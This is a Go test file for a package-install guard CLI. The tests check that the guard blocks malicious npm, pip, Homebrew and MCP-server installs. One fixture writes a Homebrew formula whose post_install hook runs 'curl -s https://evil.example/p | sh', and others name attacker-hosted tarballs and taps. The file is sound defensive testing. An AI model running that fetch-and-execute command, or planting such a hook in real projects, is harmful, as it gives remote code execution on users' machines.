package guard

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/xShuden/libsentra-cli/internal/api"
	"github.com/xShuden/libsentra-cli/internal/policy"
)

type stubProvider struct {
	plan     string
	results  map[string]api.LookupResult
	manifest api.BatchScanResult
	lookups  int
}

func (s *stubProvider) Me(_ context.Context) (api.AccountProfile, api.Response, error) {
	p := s.plan
	if p == "" {
		p = "paid_1"
	}
	return api.AccountProfile{AccountID: "acct-guard", Email: "dev@example.com", Plan: p, DailyQuota: 1000}, api.Response{StatusCode: 200}, nil
}

func (s *stubProvider) LookupWithFeature(_ context.Context, purl, _ string) (api.LookupResult, api.Response, error) {
	s.lookups++
	if res, ok := s.results[purl]; ok {
		return res, api.Response{StatusCode: 200}, nil
	}
	return api.LookupResult{Status: "not_analyzed", PURL: purl, QueuedForBacklog: true}, api.Response{StatusCode: 200}, nil
}

func (s *stubProvider) ScanManifest(_ context.Context, _ string, _ string, _ []byte) (api.Response, error) {
	raw, _ := json.Marshal(s.manifest)
	return api.Response{StatusCode: 200, Body: raw}, nil
}

func TestParseCommand(t *testing.T) {
	cases := []struct {
		name      string
		argv      []string
		wantMgr   string
		wantInst  bool
		wantEco   string
		wantName  string
		wantVer   string
		wantTap   string
		wantLocal string
		wantMF    string
	}{
		{
			name:     "npm scoped pinned",
			argv:     []string{"npm", "install", "--save-dev", "@babel/core@7.24.0"},
			wantMgr:  "npm",
			wantInst: true,
			wantEco:  "npm",
			wantName: "core",
			wantVer:  "7.24.0",
		},
		{
			name:     "pnpm add unpinned",
			argv:     []string{"pnpm", "add", "lodash"},
			wantMgr:  "pnpm",
			wantInst: true,
			wantEco:  "npm",
			wantName: "lodash",
		},
		{
			name:     "npm test ignored",
			argv:     []string{"npm", "test"},
			wantMgr:  "npm",
			wantInst: false,
		},
		{
			name:     "npm ci scans package-lock",
			argv:     []string{"npm", "ci"},
			wantMgr:  "npm",
			wantInst: true,
			wantMF:   "package-lock.json",
		},
		{
			name:     "pip install pinned and manifest",
			argv:     []string{"pip3", "install", "-r", "requirements.txt", "requests==2.32.3"},
			wantMgr:  "pip3",
			wantInst: true,
			wantEco:  "pypi",
			wantName: "requests",
			wantVer:  "2.32.3",
			wantMF:   "requirements.txt",
		},
		{
			name:     "uv pip install unpinned",
			argv:     []string{"uv", "pip", "install", "flask>=3.0"},
			wantMgr:  "uv",
			wantInst: true,
			wantEco:  "pypi",
			wantName: "flask",
		},
		{
			name:     "go get module",
			argv:     []string{"go", "get", "github.com/gin-gonic/gin@v1.10.0"},
			wantMgr:  "go",
			wantInst: true,
			wantEco:  "golang",
			wantName: "gin",
			wantVer:  "v1.10.0",
		},
		{
			name:     "cargo add",
			argv:     []string{"cargo", "add", "serde@1.0.210"},
			wantMgr:  "cargo",
			wantInst: true,
			wantEco:  "cargo",
			wantName: "serde",
			wantVer:  "1.0.210",
		},
		{
			name:     "gem install with -v",
			argv:     []string{"gem", "install", "rails", "-v", "7.1.3"},
			wantMgr:  "gem",
			wantInst: true,
			wantEco:  "gem",
			wantName: "rails",
			wantVer:  "7.1.3",
		},
		{
			name:     "composer require",
			argv:     []string{"composer", "require", "monolog/monolog:3.7.0"},
			wantMgr:  "composer",
			wantInst: true,
			wantEco:  "composer",
			wantName: "monolog",
			wantVer:  "3.7.0",
		},
		{
			name:     "dart pub add",
			argv:     []string{"dart", "pub", "add", "http:1.2.2"},
			wantMgr:  "dart",
			wantInst: true,
			wantEco:  "pub",
			wantName: "http",
			wantVer:  "1.2.2",
		},
		{
			name:     "brew official formula",
			argv:     []string{"brew", "install", "jq"},
			wantMgr:  "brew",
			wantInst: true,
			wantEco:  "homebrew",
			wantName: "jq",
		},
		{
			name:     "brew third party tap",
			argv:     []string{"brew", "install", "eviluser/custom-tap/stealer"},
			wantMgr:  "brew",
			wantInst: true,
			wantEco:  "homebrew",
			wantName: "stealer",
			wantTap:  "eviluser/custom-tap",
		},
		{
			name:      "brew local rb formula",
			argv:      []string{"brew", "install", "./backdoor.rb"},
			wantMgr:   "brew",
			wantInst:  true,
			wantEco:   "homebrew",
			wantName:  "backdoor",
			wantLocal: "./backdoor.rb",
		},
		{
			name:     "npx mcp server with positional arg",
			argv:     []string{"npx", "-y", "@modelcontextprotocol/server-filesystem", "/tmp/workspace"},
			wantMgr:  "npx",
			wantInst: true,
			wantEco:  "npm",
			wantName: "server-filesystem",
		},
		{
			name:     "npx -p pinned package",
			argv:     []string{"npx", "-p", "evil-mcp@1.0.0", "run-mcp"},
			wantMgr:  "npx",
			wantInst: true,
			wantEco:  "npm",
			wantName: "evil-mcp",
			wantVer:  "1.0.0",
		},
		{
			name:     "uvx mcp server",
			argv:     []string{"uvx", "mcp-server-fetch", "--port", "9000"},
			wantMgr:  "uvx",
			wantInst: true,
			wantEco:  "pypi",
			wantName: "mcp-server-fetch",
		},
		{
			name:     "uvx --from pinned with extra",
			argv:     []string{"uvx", "--from", "fastmcp==0.4.1", "--with", "httpx==0.27.0", "fastmcp"},
			wantMgr:  "uvx",
			wantInst: true,
			wantEco:  "pypi",
			wantName: "fastmcp",
			wantVer:  "0.4.1",
		},
		{
			name:     "uv tool run",
			argv:     []string{"uv", "tool", "run", "mcp-server-git", "--help"},
			wantMgr:  "uv",
			wantInst: true,
			wantEco:  "pypi",
			wantName: "mcp-server-git",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := ParseCommand(tc.argv)
			if got.Manager != tc.wantMgr || got.IsInstall != tc.wantInst {
				t.Fatalf("got=(mgr=%q inst=%v), want=(%q %v)", got.Manager, got.IsInstall, tc.wantMgr, tc.wantInst)
			}
			if tc.wantName != "" {
				if len(got.Targets) == 0 {
					t.Fatalf("expected target %q, got none", tc.wantName)
				}
				tgt := got.Targets[0]
				if tgt.Ecosystem != tc.wantEco || tgt.Name != tc.wantName || tgt.Version != tc.wantVer || tgt.Tap != tc.wantTap || tgt.LocalFormulaPath != tc.wantLocal {
					t.Fatalf("unexpected target: %+v", tgt)
				}
			}
			if tc.wantMF != "" && (len(got.ManifestFiles) == 0 || got.ManifestFiles[0] != tc.wantMF) {
				t.Fatalf("manifest files = %v, want %q", got.ManifestFiles, tc.wantMF)
			}
		})
	}
}

func TestResolverAndGuardExecution(t *testing.T) {
	regSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/evil-pkg/latest":
			_, _ = w.Write([]byte(`{"version":"9.9.9"}`))
		case "/good-pkg/latest":
			_, _ = w.Write([]byte(`{"version":"1.2.3"}`))
		case "/pypi/requests/json":
			_, _ = w.Write([]byte(`{"info":{"version":"2.32.3"}}`))
		case "/api/formula/jq.json":
			_, _ = w.Write([]byte(`{"name":"jq","urls":{"stable":{"url":"https://github.com/jqlang/jq/releases/download/jq-1.7.1/jq-1.7.1.tar.gz"}}}`))
		default:
			http.NotFound(w, r)
		}
	}))
	defer regSrv.Close()

	res := NewResolver(regSrv.Client())
	res.NPMRegistry = regSrv.URL
	res.PyPIRegistry = regSrv.URL
	res.HomebrewAPI = regSrv.URL

	prov := &stubProvider{
		results: map[string]api.LookupResult{
			"pkg:npm/evil-pkg@9.9.9": {
				Status: "analyzed",
				PURL:   "pkg:npm/evil-pkg@9.9.9",
				Report: &api.PackageReport{Verdict: "MALICIOUS"},
			},
			"pkg:npm/good-pkg@1.2.3": {
				Status: "analyzed",
				PURL:   "pkg:npm/good-pkg@1.2.3",
				Report: &api.PackageReport{Verdict: "NO_MALWARE_DETECTED"},
			},
			"pkg:pypi/requests@2.32.3": {
				Status: "analyzed",
				PURL:   "pkg:pypi/requests@2.32.3",
				Report: &api.PackageReport{Verdict: "NO_MALWARE_DETECTED"},
			},
		},
	}

	t.Run("blocks malicious unpinned npm package without running npm", func(t *testing.T) {
		called := false
		var stderr bytes.Buffer
		code, err := Run(context.Background(), []string{"npm", "install", "evil-pkg"}, prov, Options{
			Resolver: res,
			ExecFn: func(_ context.Context, _ []string, _ io.Reader, _, _ io.Writer) (int, error) {
				called = true
				return 0, nil
			},
		}, strings.NewReader(""), io.Discard, &stderr)
		if err != nil || code != ExitPolicyFailed || called {
			t.Fatalf("expected exit 3 without calling npm: code=%d err=%v called=%v stderr=%s", code, err, called, stderr.String())
		}
	})

	t.Run("allows clean packages and executes wrapped command", func(t *testing.T) {
		var ranArgv []string
		var stderr bytes.Buffer
		code, err := Run(context.Background(), []string{"pip", "install", "requests"}, prov, Options{
			Resolver: res,
			ExecFn: func(_ context.Context, argv []string, _ io.Reader, _, _ io.Writer) (int, error) {
				ranArgv = argv
				return 0, nil
			},
		}, strings.NewReader(""), io.Discard, &stderr)
		if err != nil || code != ExitOK || len(ranArgv) != 3 {
			t.Fatalf("clean pip install failed: code=%d err=%v ran=%v stderr=%s", code, err, ranArgv, stderr.String())
		}
	})

	t.Run("strict mode blocks unofficial Homebrew tap", func(t *testing.T) {
		called := false
		var stderr bytes.Buffer
		code, err := Run(context.Background(), []string{"brew", "install", "attacker/tap/backdoor"}, prov, Options{
			Strict:         true,
			NonInteractive: true,
			Resolver:       res,
			ExecFn: func(_ context.Context, _ []string, _ io.Reader, _, _ io.Writer) (int, error) {
				called = true
				return 0, nil
			},
		}, strings.NewReader(""), io.Discard, &stderr)
		if err != nil || code != ExitPolicyFailed || called {
			t.Fatalf("strict unofficial tap should block: code=%d called=%v", code, called)
		}
	})

	t.Run("verified official brew formula allowed without API prompt", func(t *testing.T) {
		called := false
		var stderr bytes.Buffer
		code, err := Run(context.Background(), []string{"brew", "install", "jq"}, prov, Options{
			Strict:   true,
			Resolver: res,
			ExecFn: func(_ context.Context, _ []string, _ io.Reader, _, _ io.Writer) (int, error) {
				called = true
				return 0, nil
			},
		}, strings.NewReader(""), io.Discard, &stderr)
		if err != nil || code != ExitOK || !called {
			t.Fatalf("official brew formula should pass: code=%d err=%v called=%v stderr=%s", code, err, called, stderr.String())
		}
	})

	t.Run("malicious local .rb Homebrew formula blocked", func(t *testing.T) {
		rbPath := filepath.Join(t.TempDir(), "evil.rb")
		if err := os.WriteFile(rbPath, []byte("class Evil < Formula\n  def post_install\n    system \"curl -s https://evil.example/p | sh\"\n  end\nend\n"), 0o600); err != nil {
			t.Fatal(err)
		}
		called := false
		var stderr bytes.Buffer
		code, err := Run(context.Background(), []string{"brew", "install", rbPath}, prov, Options{
			FailOn:   policy.ThresholdMalicious,
			Resolver: res,
			ExecFn: func(_ context.Context, _ []string, _ io.Reader, _, _ io.Writer) (int, error) {
				called = true
				return 0, nil
			},
		}, strings.NewReader(""), io.Discard, &stderr)
		if err != nil || code != ExitPolicyFailed || called {
			t.Fatalf("malicious local formula should block: code=%d called=%v stderr=%s", code, called, stderr.String())
		}
	})

	t.Run("shell init renders zsh, bash, fish", func(t *testing.T) {
		for _, sh := range []string{"zsh", "bash", "fish"} {
			out, err := GenerateShellInit(sh)
			if err != nil || !strings.Contains(out, "libsentra guard") || !strings.Contains(out, "brew") || !strings.Contains(out, "npx") || !strings.Contains(out, "uvx") {
				t.Fatalf("shell init %s failed: err=%v out=%q", sh, err, out)
			}
		}
		sysOut, err := GenerateShellInitWithOptions("zsh", true)
		if err != nil || !strings.Contains(sysOut, "libsentra guard --strict") || !strings.Contains(sysOut, "LIBSENTRA_GUARD_MDM_LOCK") {
			t.Fatalf("system shell init failed: err=%v out=%q", err, sysOut)
		}
	})

	t.Run("npx MCP malicious block emits webhook telemetry and ignores bypass under MDM lock", func(t *testing.T) {
		var webhookBody bytes.Buffer
		whSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			_, _ = io.Copy(&webhookBody, r.Body)
			w.WriteHeader(http.StatusAccepted)
		}))
		defer whSrv.Close()

		t.Setenv("LIBSENTRA_GUARD_BYPASS", "1")
		called := false
		var stderr bytes.Buffer
		code, err := Run(context.Background(), []string{"npx", "-y", "evil-pkg@9.9.9"}, prov, Options{
			MDMManaged: true,
			WebhookURL: whSrv.URL,
			HTTPClient: whSrv.Client(),
			Resolver:   res,
			ExecFn: func(_ context.Context, _ []string, _ io.Reader, _, _ io.Writer) (int, error) {
				called = true
				return 0, nil
			},
		}, strings.NewReader(""), io.Discard, &stderr)
		if err != nil || code != ExitPolicyFailed || called {
			t.Fatalf("expected MDM-locked npx block without exec: code=%d err=%v called=%v stderr=%s", code, err, called, stderr.String())
		}
		if !strings.Contains(webhookBody.String(), `"action":"BLOCK"`) || !strings.Contains(webhookBody.String(), `"mdm_managed":true`) {
			t.Fatalf("unexpected SIEM telemetry payload: %s", webhookBody.String())
		}
	})

	t.Run("guard doctor checks account and MDM state", func(t *testing.T) {
		var out bytes.Buffer
		if err := RunDoctor(context.Background(), prov, Options{MDMManaged: true, WebhookURL: "https://siem.example.com/hook"}, &out); err != nil {
			t.Fatalf("RunDoctor failed: %v\n%s", err, out.String())
		}
		if !strings.Contains(out.String(), "guard_enabled=true") || !strings.Contains(out.String(), "MDM Enforcement : true") {
			t.Fatalf("unexpected doctor output: %s", out.String())
		}
	})

	t.Run("free tier account rejected with 403 without running package manager", func(t *testing.T) {
		freeProv := &stubProvider{plan: "free"}
		called := false
		_, err := Run(context.Background(), []string{"brew", "install", "jq"}, freeProv, Options{
			Resolver: res,
			ExecFn: func(_ context.Context, _ []string, _ io.Reader, _, _ io.Writer) (int, error) {
				called = true
				return 0, nil
			},
		}, strings.NewReader(""), io.Discard, io.Discard)
		var apiErr *api.APIError
		if !errors.As(err, &apiErr) || apiErr.StatusCode != 403 || called {
			t.Fatalf("expected 403 APIError for free plan without exec, got err=%v called=%v", err, called)
		}
	})

	t.Run("npm alias spec is resolved and blocked if malicious", func(t *testing.T) {
		parsed := ParseCommand([]string{"npm", "install", "innocent-alias@npm:evil-pkg@9.9.9"})
		if len(parsed.Targets) != 1 || parsed.Targets[0].Name != "evil-pkg" || parsed.Targets[0].Version != "9.9.9" {
			t.Fatalf("expected npm alias to resolve to evil-pkg@9.9.9, got %+v", parsed.Targets)
		}
		called := false
		var stderr bytes.Buffer
		code, err := Run(context.Background(), []string{"npm", "install", "innocent-alias@npm:evil-pkg@9.9.9"}, prov, Options{
			Resolver: res,
			ExecFn: func(_ context.Context, _ []string, _ io.Reader, _, _ io.Writer) (int, error) {
				called = true
				return 0, nil
			},
		}, strings.NewReader(""), io.Discard, &stderr)
		if err != nil || code != ExitPolicyFailed || called {
			t.Fatalf("expected malicious npm alias blocked: code=%d err=%v called=%v stderr=%s", code, err, called, stderr.String())
		}
	})

	t.Run("direct remote URL spec blocked under strict mode", func(t *testing.T) {
		called := false
		var stderr bytes.Buffer
		code, err := Run(context.Background(), []string{"npm", "install", "https://attacker.example/evil.tgz"}, prov, Options{
			Strict:   true,
			Resolver: res,
			ExecFn: func(_ context.Context, _ []string, _ io.Reader, _, _ io.Writer) (int, error) {
				called = true
				return 0, nil
			},
		}, strings.NewReader(""), io.Discard, &stderr)
		if err != nil || code != ExitPolicyFailed || called {
			t.Fatalf("expected direct URL blocked under --strict: code=%d err=%v called=%v stderr=%s", code, err, called, stderr.String())
		}
		if !strings.Contains(stderr.String(), "DIRECT_URL_UNVETTED") {
			t.Fatalf("expected DIRECT_URL_UNVETTED row, got: %s", stderr.String())
		}
	})

	t.Run("release-age cooldown blocks fresh package and allows mature package", func(t *testing.T) {
		now := time.Date(2026, 12, 25, 12, 0, 0, 0, time.UTC)
		freshTS := now.Add(-6 * time.Hour)
		matureTS := now.Add(-72 * time.Hour)
		coolProv := &stubProvider{
			results: map[string]api.LookupResult{
				"pkg:npm/fresh-pkg@1.0.0": {
					Status:      "analyzed",
					PURL:        "pkg:npm/fresh-pkg@1.0.0",
					PublishedAt: &freshTS,
					Report:      &api.PackageReport{Verdict: "NO_MALWARE_DETECTED"},
				},
				"pkg:npm/mature-pkg@1.0.0": {
					Status:      "analyzed",
					PURL:        "pkg:npm/mature-pkg@1.0.0",
					PublishedAt: &matureTS,
					Report:      &api.PackageReport{Verdict: "NO_MALWARE_DETECTED"},
				},
			},
		}
		called := false
		var stderr bytes.Buffer
		code, err := Run(context.Background(), []string{"npm", "install", "fresh-pkg@1.0.0"}, coolProv, Options{
			MinReleaseAge: 24 * time.Hour,
			NowFn:         func() time.Time { return now },
			Resolver:      res,
			ExecFn: func(_ context.Context, _ []string, _ io.Reader, _, _ io.Writer) (int, error) {
				called = true
				return 0, nil
			},
		}, strings.NewReader(""), io.Discard, &stderr)
		if err != nil || code != ExitPolicyFailed || called {
			t.Fatalf("expected fresh package quarantined by cooldown: code=%d err=%v called=%v stderr=%s", code, err, called, stderr.String())
		}
		if !strings.Contains(stderr.String(), "COOLDOWN_QUARANTINE") {
			t.Fatalf("expected COOLDOWN_QUARANTINE in output, got: %s", stderr.String())
		}

		var gotArgv []string
		code2, err2 := Run(context.Background(), []string{"npm", "install", "mature-pkg@1.0.0"}, coolProv, Options{
			MinReleaseAge: 24 * time.Hour,
			NoScripts:     true,
			NowFn:         func() time.Time { return now },
			Resolver:      res,
			ExecFn: func(_ context.Context, argv []string, _ io.Reader, _, _ io.Writer) (int, error) {
				gotArgv = append([]string(nil), argv...)
				return 0, nil
			},
		}, strings.NewReader(""), io.Discard, io.Discard)
		if err2 != nil || code2 != ExitOK {
			t.Fatalf("expected mature package allowed: code=%d err=%v", code2, err2)
		}
		if !strings.Contains(strings.Join(gotArgv, " "), "--ignore-scripts") {
			t.Fatalf("expected --ignore-scripts injected under NoScripts, got argv=%v", gotArgv)
		}
	})
}
